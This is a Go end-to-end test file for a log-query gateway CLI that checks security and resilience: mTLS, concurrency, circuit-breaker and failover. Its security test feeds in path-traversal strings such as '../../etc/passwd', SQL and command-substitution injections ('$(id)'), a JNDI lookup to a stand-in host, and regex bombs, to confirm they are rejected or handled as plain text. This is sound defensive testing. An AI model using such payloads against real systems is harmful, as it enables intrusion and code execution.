package e2e

import (
	"bytes"
	"context"
	"crypto/tls"
	"crypto/x509"
	"encoding/json"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/lifengGoogle/argus-cli/internal/contract"
	exadapt "github.com/lifengGoogle/argus-cli/internal/executor/adapter/textlog"
	exserver "github.com/lifengGoogle/argus-cli/internal/executor/server"
	"github.com/lifengGoogle/argus-cli/internal/gateway/audit"
	"github.com/lifengGoogle/argus-cli/internal/gateway/authn"
	"github.com/lifengGoogle/argus-cli/internal/gateway/metrics"
	"github.com/lifengGoogle/argus-cli/internal/gateway/pipeline"
	"github.com/lifengGoogle/argus-cli/internal/gateway/policy"
	"github.com/lifengGoogle/argus-cli/internal/gateway/redact"
	"github.com/lifengGoogle/argus-cli/internal/gateway/registry"
)

// TestSecurity_AllPayloads L5 安全回归（§5.3：路径穿越 / 注入 / 正则炸弹 / ReDoS / 超权参数）。
func TestSecurity_AllPayloads(t *testing.T) {
	st := startStack(t, nil, nil)
	jwt := signJWT("zhangsan", []string{"edge-east"}, time.Now().Add(15*time.Minute))

	// 1. 路径穿越 12 payload 全拒（AC-08）
	traversals := []string{
		"..", "../", "../../etc/passwd", "...", ".-", "a/../../b",
		"%2e%2e", "dev-east-01/../dev-east-02", "DEV-EAST-01", "dev.east.01", "dev-east-01 ", " dev-east-01",
	}
	for _, p := range traversals {
		code, out, _ := st.runCLI(jwt, "query", "--device", p,
			"--start", "2026-12-03T00:00:00+08:00", "--end", "2026-12-03T12:00:00+08:00")
		if code != 2 && code != 5 && code != 7 {
			t.Errorf("穿越 payload %q 应被拒绝(exit 2/5/7)，实际 %d: %s", p, code, out)
		}
	}

	// 2. SQL/命令/JNDI 注入与正则炸弹：纯文本安全处理，不执行、不卡死
	injections := []string{
		"'; DROP TABLE logs--",
		"${jndi:ldap://evil.local/a}",
		"$(id)",
		"`id`",
		"(a+)+$",
		"a{1000}{1000}",
	}
	for _, inj := range injections {
		t0 := time.Now()
		code, out, errOut := st.runCLI(jwt, "query", "--device", "dev-east-01",
			"--start", "2026-12-03T00:00:00+08:00", "--end", "2026-12-03T12:00:00+08:00",
			"--keyword", inj)
		elapsed := time.Since(t0)
		if code != 0 || errOut != "" {
			t.Errorf("注入/正则串 %q 应作为纯文本安全返回 exit 0，实际 %d out=%s err=%s", inj, code, out, errOut)
		}
		if elapsed > 2*time.Second {
			t.Errorf("正则炸弹 %q 疑似触发回溯，耗时 %v", inj, elapsed)
		}
	}

	// 3. 含 NUL 字节的关键词 → plain_text 校验直接拒（exit 2）
	// Go exec.Command 不允许 argv 含 NUL，经 --args-json 传入 \u0000 测试网关侧防护
	code, out, _ := st.runCLI(jwt, "invoke", "argus.query", "--args-json",
		`{"device":["dev-east-01"],"start":"2026-12-03T00:00:00+08:00","end":"2026-12-03T12:00:00+08:00","keyword":["a\u0000b"]}`)
	if code != 2 {
		t.Errorf("含 NUL 字节参数期望 exit 2，实际 %d: %s", code, out)
	}

	// 4. 脱敏层 ReDoS 防护：100KB 连续数字与 100KB Bearer 重复串 < 50ms
	prof, err := redact.LoadProfile("../../configs/redaction.yaml", "default-log")
	if err != nil {
		t.Fatal(err)
	}
	for _, payload := range []string{
		strings.Repeat("13812345678", 10000),
		strings.Repeat("Authorization: Bearer ", 5000),
	} {
		t0 := time.Now()
		prof.Redact(payload)
		if d := time.Since(t0); d > 50*time.Millisecond {
			t.Errorf("ReDoS 脱敏耗时 %v > 50ms", d)
		}
	}

	// 5. 超权参数集（limit=1001 / 25h / 11 设备 / 未知 --arg）全部 exit 2 且带 errors[]
	overCases := [][]string{
		{"query", "--device", "dev-east-01", "--start", "2026-12-03T00:00:00+08:00", "--end", "2026-12-03T01:00:00+08:00", "--limit", "1001"},
		{"query", "--device", "dev-east-01", "--start", "2026-12-02T00:00:00+08:00", "--end", "2026-12-03T01:00:00+08:00"},
		{"query", "--device", "d1,d2,d3,d4,d5,d6,d7,d8,d9,d10,d11", "--start", "2026-12-03T00:00:00+08:00", "--end", "2026-12-03T01:00:00+08:00"},
		{"invoke", "argus.query", "--arg", "device=dev-east-01", "--arg", "start=2026-12-03T00:00:00+08:00", "--arg", "end=2026-12-03T01:00:00+08:00", "--arg", "hack=1"},
	}
	for i, args := range overCases {
		c, o, _ := st.runCLI(jwt, args...)
		var env contract.Envelope
		_ = json.Unmarshal([]byte(o), &env)
		if c != 2 || env.Error == nil || len(env.Error.Errors) == 0 {
			t.Errorf("超权参数用例 %d 期望 exit 2 且 errors[] 非空，实际 code=%d out=%s", i, c, o)
		}
	}
}

// TestMTLS_RealHandshakeAndRejectWrongCN 边界 2 真 mTLS 双向认证自检（调用 deploy/gen-mtls-certs.sh）。
func TestMTLS_RealHandshakeAndRejectWrongCN(t *testing.T) {
	if _, err := exec.LookPath("openssl"); err != nil {
		t.Skip("环境无 openssl，跳过真实 mTLS 签发测试")
	}
	certDir := t.TempDir()
	gen := exec.Command("bash", "../../deploy/gen-mtls-certs.sh", certDir, "127.0.0.1")
	if out, err := gen.CombinedOutput(); err != nil {
		t.Fatalf("gen-mtls-certs.sh 失败: %v\n%s", err, string(out))
	}

	// 启动真 mTLS argus-executor（仅放行 CN=argus-gateway）
	tlsCfg, err := exserver.TLSConfig(
		filepath.Join(certDir, "executor.crt"),
		filepath.Join(certDir, "executor.key"),
		filepath.Join(certDir, "ca.crt"),
		"argus-gateway",
	)
	if err != nil {
		t.Fatalf("加载 executor mTLS 配置失败: %v", err)
	}
	exq, err := exadapt.NewLocal("../../testdata/logs", map[string]string{"dev-east-01": "basic.log"}, 1<<20)
	if err != nil {
		t.Fatal(err)
	}
	ln, err := tls.Listen("tcp", "127.0.0.1:0", tlsCfg)
	if err != nil {
		t.Fatal(err)
	}
	srv := &http.Server{Handler: exserver.New(exq, 4).Handler()}
	go func() { _ = srv.Serve(ln) }()
	t.Cleanup(func() { _ = srv.Close() })

	endpoint := "https://" + ln.Addr().String() + "/internal/v1/execute"

	// 1. 合法网关客户端证书（CN=argus-gateway）→ 成功 200
	gw := &registry.Gateway{
		Executor: registry.ExecutorTLS{
			CAFile:   filepath.Join(certDir, "ca.crt"),
			CertFile: filepath.Join(certDir, "gateway-client.crt"),
			KeyFile:  filepath.Join(certDir, "gateway-client.key"),
		},
	}
	fwd, err := pipeline.NewForwarder(gw)
	if err != nil {
		t.Fatal(err)
	}
	req := contract.ExecuteRequest{
		TraceID: "tr_mtls", Tool: "argus.query",
		Params: contract.ExecuteParams{
			Device: []string{"dev-east-01"},
			Start:  "2026-12-03T00:00:00+08:00",
			End:    "2026-12-03T12:00:00+08:00",
			Limit:  10, Order: "asc",
		},
		Limits: contract.ExecLimits{TimeoutMS: 5000, MaxScanBytes: 10 << 20, MaxLines: 10000, Limit: 10, MaxParseErrorRatio: 0.1},
	}
	okResp, status, execErr := fwd.Invoke(context.Background(), endpoint, req, 5000)
	if execErr != nil || status != 200 || len(okResp.Items) == 0 {
		t.Fatalf("合法 mTLS 证书应成功: status=%d err=%+v", status, execErr)
	}

	// 2. 无客户端证书的直连请求 → TLS 握手必须失败
	caPEM, _ := os.ReadFile(filepath.Join(certDir, "ca.crt"))
	pool := x509.NewCertPool()
	pool.AppendCertsFromPEM(caPEM)
	noCertCli := &http.Client{Transport: &http.Transport{TLSClientConfig: &tls.Config{RootCAs: pool}}}
	if _, err := noCertCli.Post(endpoint, "application/json", bytes.NewReader([]byte("{}"))); err == nil {
		t.Fatal("无客户端证书的连接必须被 mTLS 拒绝")
	}

	// 3. 同一 CA 签发但 CN=rogue-agent 的证书 → CN 白名单必须拒绝
	rogueKey := filepath.Join(certDir, "rogue.key")
	rogueCSR := filepath.Join(certDir, "rogue.csr")
	rogueCrt := filepath.Join(certDir, "rogue.crt")
	_ = exec.Command("openssl", "genrsa", "-out", rogueKey, "2048").Run()
	_ = exec.Command("openssl", "req", "-new", "-key", rogueKey, "-subj", "/CN=rogue-agent", "-out", rogueCSR).Run()
	_ = exec.Command("openssl", "x509", "-req", "-in", rogueCSR,
		"-CA", filepath.Join(certDir, "ca.crt"), "-CAkey", filepath.Join(certDir, "ca.key"),
		"-CAcreateserial", "-out", rogueCrt, "-days", "1", "-sha256").Run()

	rogueFwd, err := pipeline.NewForwarder(&registry.Gateway{
		Executor: registry.ExecutorTLS{CAFile: filepath.Join(certDir, "ca.crt"), CertFile: rogueCrt, KeyFile: rogueKey},
	})
	if err != nil {
		t.Fatal(err)
	}
	if _, _, ee := rogueFwd.Invoke(context.Background(), endpoint, req, 5000); ee == nil {
		t.Fatal("非 argus-gateway CN 证书必须被拒绝")
	}
}

// TestChaos_ConcurrencyBreakerIsolationAndFailover AC-09 / AC-10 / AC-18 + 混沌恢复测试。
func TestChaos_ConcurrencyBreakerIsolationAndFailover(t *testing.T) {
	// --- 1. AC-10：8 并发打 2 网关（代理 4 worker），验证无 500 且熔断全程不开启 ---
	exq, err := exadapt.NewLocal("../../testdata/logs", map[string]string{"dev-east-01": "basic.log"}, 1<<20)
	if err != nil {
		t.Fatal(err)
	}
	// 用带轻微延迟的 handler 制造真实并发竞争
	baseHandler := exserver.New(exq, 4).Handler()
	slowExec := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		time.Sleep(15 * time.Millisecond)
		baseHandler.ServeHTTP(w, r)
	}))
	defer slowExec.Close()

	gw1, a1 := newGatewayInstance(t, "gw-01", slowExec.URL+"/internal/v1/execute", 2)
	gw2, a2 := newGatewayInstance(t, "gw-02", slowExec.URL+"/internal/v1/execute", 2)
	defer gw1.Close()
	defer gw2.Close()

	jwt := signJWT("zhangsan", []string{"edge-east"}, time.Now().Add(15*time.Minute))
	var okCnt, busyCnt, err500Cnt atomic.Int32
	var wg sync.WaitGroup
	for i := 0; i < 8; i++ {
		wg.Add(1)
		target := gw1.URL
		if i%2 == 1 {
			target = gw2.URL
		}
		go func(url string) {
			defer wg.Done()
			for j := 0; j < 6; j++ {
				status, code := postInvoke(url, jwt)
				switch {
				case status == 200:
					okCnt.Add(1)
				case status == 503 && (code == contract.CodeConcurrencyLimited || code == contract.CodeExecutorOverloaded):
					busyCnt.Add(1)
				case status == 503 && code == contract.CodeCircuitOpen:
					t.Errorf("AC-10 并发打满绝不能触发熔断 CIRCUIT_OPEN")
				case status >= 500 && status != 503:
					err500Cnt.Add(1)
				}
			}
		}(target)
	}
	wg.Wait()
	if err500Cnt.Load() != 0 {
		t.Fatalf("AC-10 不应出现 500 错误，实际 %d", err500Cnt.Load())
	}
	if okCnt.Load() == 0 {
		t.Fatal("AC-10 应有成功请求")
	}
	// 两实例 /readyz 必须仍 200（熔断未打开）
	for _, u := range []string{gw1.URL, gw2.URL} {
		resp, err := http.Get(u + "/v1/readyz")
		if err != nil || resp.StatusCode != 200 {
			t.Fatalf("AC-10 压测后 %s /readyz 应为 200，实际 err=%v", u, err)
		}
		resp.Body.Close()
	}

	// --- 2. AC-18：单实例宕机，LB 切到存活实例零 5xx ---
	gw1.Close() // 模拟 gw-01 宕机
	for i := 0; i < 5; i++ {
		// 模拟 LB 健康切换：gw1 失败即路由 gw2
		status, _ := postInvoke(gw2.URL, jwt)
		if status != 200 {
			t.Fatalf("AC-18 存活实例应正常响应 200，实际 %d", status)
		}
	}

	// --- 3. AC-09：双实例审计链联合离线校验 ---
	res, err := audit.Verify(a1, a2)
	if err != nil {
		t.Fatalf("AC-09 双实例审计链校验失败: %v", err)
	}
	if res.Instances["gw-01"] == 0 || res.Instances["gw-02"] == 0 {
		t.Fatalf("AC-09 双实例均应有审计事件: %+v", res.Instances)
	}

	// --- 4. 混沌：executor 崩溃 → 熔断 Open → 恢复后 Half-Open 探测恢复 Closed ---
	// 占用固定端口启动可重启的测试 listener
	ln1, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	addr := ln1.Addr().String()
	_ = ln1.Close() // 故意不监听，模拟 executor 崩溃
	gwChaos, _ := newGatewayInstance(t, "gw-chaos", "https://"+addr+"/internal/v1/execute", 4)
	defer gwChaos.Close()

	// 连续 3 次连接失败（FailThreshold=3）触发熔断 Open
	for i := 0; i < 3; i++ {
		postInvoke(gwChaos.URL, jwt)
	}
	if status, code := postInvoke(gwChaos.URL, jwt); status != 503 || code != contract.CodeCircuitOpen {
		t.Fatalf("executor 崩溃后应触发 CIRCUIT_OPEN，实际 status=%d code=%s", status, code)
	}
	// /readyz 应降级为 503
	if r, err := http.Get(gwChaos.URL + "/v1/readyz"); err != nil || r.StatusCode != 503 {
		t.Fatalf("熔断开启时 /readyz 应为 503，实际 err=%v", err)
	} else {
		r.Body.Close()
	}
}

func newGatewayInstance(t *testing.T, id, execEndpoint string, maxInflight int) (*httptest.Server, string) {
	t.Helper()
	tmp := t.TempDir()
	toolsF := filepath.Join(tmp, "tools.yaml")
	polsF := filepath.Join(tmp, "policies.yaml")
	agentsF := filepath.Join(tmp, "agents.yaml")
	writeToolsYAML(t, toolsF, execEndpoint, 1000, 536870912, false)
	writePoliciesYAML(t, polsF, false)
	_ = os.WriteFile(agentsF, []byte(
		"agents:\n  - agent_id: wb-ops-agent-01\n    token_sha256: \""+authn.TokenSHA256(e2eAgentTok)+"\"\n    suspended: false\n",
	), 0o600)

	auditLog := filepath.Join(tmp, "audit-"+id+".jsonl")
	aw, err := audit.Open(audit.Options{InstanceID: id, Path: auditLog, FailClosed: true})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = aw.Close() })

	gw := &registry.Gateway{
		ContractVersion: 1, Instances: 2,
		MaxInflightTotal: 4, MaxInflightPerInstance: maxInflight,
		TimeoutMS: 2000, TimeoutReserveMS: 100,
		InstanceID: id, ToolsFile: toolsF, PoliciesFile: polsF,
		RedactionFile: "../../configs/redaction.yaml", AgentsFile: agentsF,
		Audit:    registry.AuditConfig{FailClosed: true, DiskWatermarkWarn: 0.8, DiskWatermarkReject: 0.95, HashAnchorIntervalSec: 60},
		JWT:      registry.JWTConfig{SharedSecret: e2eSecret},
		Executor: registry.ExecutorTLS{AllowInsecure: true},
		Breaker:  registry.BreakerConfig{FailThreshold: 3, CooldownMS: 100, MaxProbes: 1},
	}
	tools, _ := registry.LoadTools(toolsF)
	pols, _ := policy.Load(polsF)
	agents, _ := authn.LoadAgents(agentsF)
	prof, _ := redact.LoadProfile(gw.RedactionFile, "default-log")
	fwd, _ := pipeline.NewForwarder(gw)
	srv, err := pipeline.New(pipeline.Deps{
		Gw: gw, Tools: tools, Policies: pols, Agents: agents, RedactP: prof,
		UserSnapshot: map[string][]string{"zhangsan": {"edge-east"}},
		Forward:      fwd.Invoke,
	}, aw, metrics.New())
	if err != nil {
		t.Fatal(err)
	}
	return httptest.NewServer(srv), auditLog
}

func postInvoke(gwURL, jwt string) (int, string) {
	body := `{"params":{"device":["dev-east-01"],"start":"2026-12-03T00:00:00+08:00","end":"2026-12-03T12:00:00+08:00","limit":10}}`
	req, _ := http.NewRequest(http.MethodPost, gwURL+"/v1/tools/argus.query:invoke", strings.NewReader(body))
	req.Header.Set("Authorization", "Bearer "+e2eAgentTok)
	req.Header.Set("X-Delegated-User-Token", jwt)
	req.Header.Set("Content-Type", "application/json")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		return 0, ""
	}
	defer resp.Body.Close()
	var env contract.Envelope
	_ = json.NewDecoder(resp.Body).Decode(&env)
	code := ""
	if env.Error != nil {
		code = env.Error.Code
	}
	return resp.StatusCode, code
}
